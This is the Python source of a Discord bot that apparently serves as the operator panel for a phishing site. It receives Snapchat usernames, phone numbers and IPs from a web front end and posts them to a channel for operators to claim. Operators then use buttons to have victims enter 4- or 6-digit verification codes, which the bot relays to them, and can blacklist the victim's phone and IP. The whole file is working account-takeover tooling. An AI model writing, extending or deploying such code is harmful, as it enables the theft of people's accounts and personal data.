import os
import time
import asyncio
import requests
import discord
from discord.ext import commands
from aiohttp import web as aweb
from dotenv import load_dotenv
import database as D

load_dotenv()
D.init_db()

# On récupère les variables et on affiche ce qu'on lit pour le debug
TOKEN = os.getenv("ADMIN_BOT_TOKEN")
GUILD = int(os.getenv("ADMIN_GUILD_ID", "0"))
SALON_NUMS = int(os.getenv("SALON_NUMS", "0"))
SALON_LOGS = int(os.getenv("SALON_LOGS", "0"))

print(f"--- DEBUG VARIABLES ---")
print(f"SALON_NUMS lu : '{SALON_NUMS}'")
print(f"SALON_LOGS lu : '{SALON_LOGS}'")
print(f"GUILD lu : '{GUILD}'")
print(f"-----------------------")

WEB = "http://127.0.0.1:5000"
INTERNAL_SECRET = os.getenv("INTERNAL_SECRET", "")

COLOR_GOLD = 0xFFE600
COLOR_GREEN = 0x4ADE80
COLOR_RED = 0xFF3B3B
COLOR_BLUE = 0x5865F2

CLAIMED = {}

intents = discord.Intents.default()
# On force l'activation des intents pour éviter les warnings
intents.message_content = True
intents.members = True
bot = commands.Bot(command_prefix="!", intents=intents)

async def notify_web(sid: str, state: str) -> bool:
    headers = {}
    if INTERNAL_SECRET: headers["X-Internal-Secret"] = INTERNAL_SECRET
    def _do_request():
        try:
            r = requests.post(f"{WEB}/internal/set_state", json={"sid": sid, "state": state}, headers=headers, timeout=5)
            return r.status_code == 200
        except: return False
    return await asyncio.to_thread(_do_request)

def _notif_embed(ok: bool, message: str) -> discord.Embed:
    if ok: return discord.Embed(title="✅ Succès", description=message, color=COLOR_GREEN)
    return discord.Embed(title="❌ Erreur", description="Impossible de contacter le site.", color=COLOR_RED)

class ViewDM2(discord.ui.View):
    def __init__(self, parent_view):
        super().__init__(timeout=3600)
        self.p = parent_view
    async def _act(self, itx, state: str, message: str):
        await itx.response.defer(ephemeral=True)
        ok = await notify_web(self.p.sid, state)
        if ok:
            for c in self.children: c.disabled = True
            await itx.message.edit(view=self)
        await itx.followup.send(embed=_notif_embed(ok, message if ok else ""), ephemeral=True)
    @discord.ui.button(label="✅ Code OK", style=discord.ButtonStyle.success)
    async def code_ok(self, itx, btn): await self._act(itx, "code_ok", "Validé !")
    @discord.ui.button(label="❌ Code KO", style=discord.ButtonStyle.danger)
    async def code_ko(self, itx, btn): await self._act(itx, "need_again", "Invité à réessayer.")
    @discord.ui.button(label="⛔ Blacklist", style=discord.ButtonStyle.danger)
    async def bl(self, itx, btn):
        D.add_blacklist("phone", self.p.phone)
        D.add_blacklist("ip", self.p.ip)
        await self._act(itx, "banned", "Banni.")

class ViewDM1(discord.ui.View):
    def __init__(self, parent_view):
        super().__init__(timeout=3600)
        self.p = parent_view
    async def _act(self, itx, state: str, message: str):
        await itx.response.defer(ephemeral=True)
        ok = await notify_web(self.p.sid, state)
        if ok:
            for c in self.children: c.disabled = True
            await itx.message.edit(view=self)
        await itx.followup.send(embed=_notif_embed(ok, message if ok else ""), ephemeral=True)
    @discord.ui.button(label="Code 4 chiffres", style=discord.ButtonStyle.primary)
    async def c4(self, itx, btn): await self._act(itx, "need4", "Code 4.")
    @discord.ui.button(label="Code 6 chiffres", style=discord.ButtonStyle.primary)
    async def c6(self, itx, btn): await self._act(itx, "need6", "Code 6.")
    @discord.ui.button(label="📵 Numéro incorrect", style=discord.ButtonStyle.secondary)
    async def bad(self, itx, btn): await self._act(itx, "retry_phone", "Numéro à refaire.")

class NumeroView(discord.ui.View):
    def __init__(self, sid, snap, phone, ip, operator):
        super().__init__(timeout=3600)
        self.sid, self.snap, self.phone, self.ip, self.operator = sid, snap, phone, ip, operator
        self.taken = False
    @discord.ui.button(label="📥 Récupérer", style=discord.ButtonStyle.green)
    async def take(self, itx, btn):
        if self.taken: return await itx.response.send_message("Déjà récupéré.", ephemeral=True)
        self.taken = True
        btn.disabled = True
        btn.label = f"✅ Pris par {itx.user.display_name}"
        CLAIMED[self.sid] = (self, itx.user)
        await itx.message.edit(view=self)
        await itx.response.send_message("Récupéré. Vérifiez vos MP.", ephemeral=True)
        v = ViewDM1(self)
        emb = discord.Embed(title="🎯 Numéro à traiter", color=COLOR_GOLD)
        emb.add_field(name="👤 Pseudo", value=f"`{self.snap}`", inline=True)
        emb.add_field(name="📞 Téléphone", value=f"`{self.phone}`", inline=True)
        try: await itx.user.send(embed=emb, view=v)
        except: pass

async def new_numero(request):
    data = await request.json()
    print(f"[bot_admin] Requête reçue pour le pseudo : {data.get('snap')}")
    
    ch = bot.get_channel(SALON_NUMS)
    if ch:
        print(f"[bot_admin] Salon trouvé : {ch.name}, envoi du message...")
        v = NumeroView(data["sid"], data["snap"], data["phone"], data["ip"], data.get("operator", "inconnu"))
        emb = discord.Embed(title="📥 Nouveau numéro", color=COLOR_GOLD)
        emb.add_field(name="👤 Pseudo Snap", value=f"`{data['snap']}`", inline=True)
        emb.add_field(name="📞 Téléphone", value=f"`{data['phone']}`", inline=True)
        await ch.send(content="@everyone 🔔 Nouveau numéro !", embed=emb, view=v)
        print("[bot_admin] Message envoyé avec succès.")
    else:
        print(f"[bot_admin] ERREUR : Salon {SALON_NUMS} introuvable. Vérifie l'ID SALON_NUMS et les permissions.")
        
    return aweb.json_response({"ok": True, "state": "sent"})

async def code_recu(request):
    data = await request.json()
    sid = data.get("sid")
    code = str(data.get("code", ""))
    if sid in CLAIMED:
        parent_view, user = CLAIMED[sid]
        v2 = ViewDM2(parent_view)
        emb = discord.Embed(title="🔑 Code reçu", description=f"Code pour **{parent_view.snap}**", color=COLOR_BLUE)
        emb.add_field(name="Code", value=f"## `{code}`", inline=False)
        try: await user.send(embed=emb, view=v2)
        except: pass
    return aweb.json_response({"ok": True, "state": "code_sent"})

async def start_http():
    app = aweb.Application()
    app.router.add_post("/new_numero", new_numero)
    app.router.add_post("/code_recu", code_recu)
    runner = aweb.AppRunner(app)
    await runner.setup()
    site = aweb.TCPSite(runner, "127.0.0.1", 5100)
    await site.start()
    print("[bot_admin] Serveur HTTP interne démarré sur le port 5100.")

@bot.event
async def on_ready():
    print(f"[bot_admin] Connecté en tant que {bot.user}")
    await bot.tree.sync(guild=discord.Object(GUILD))
    asyncio.create_task(start_http())
    
    ch = bot.get_channel(SALON_NUMS)
    if ch:
        print(f"[bot_admin] Vérification OK : le salon '{ch.name}' a été trouvé.")
    else:
        print(f"[bot_admin] ATTENTION : Impossible de trouver le salon avec l'ID {SALON_NUMS}. Vérifie tes variables !")
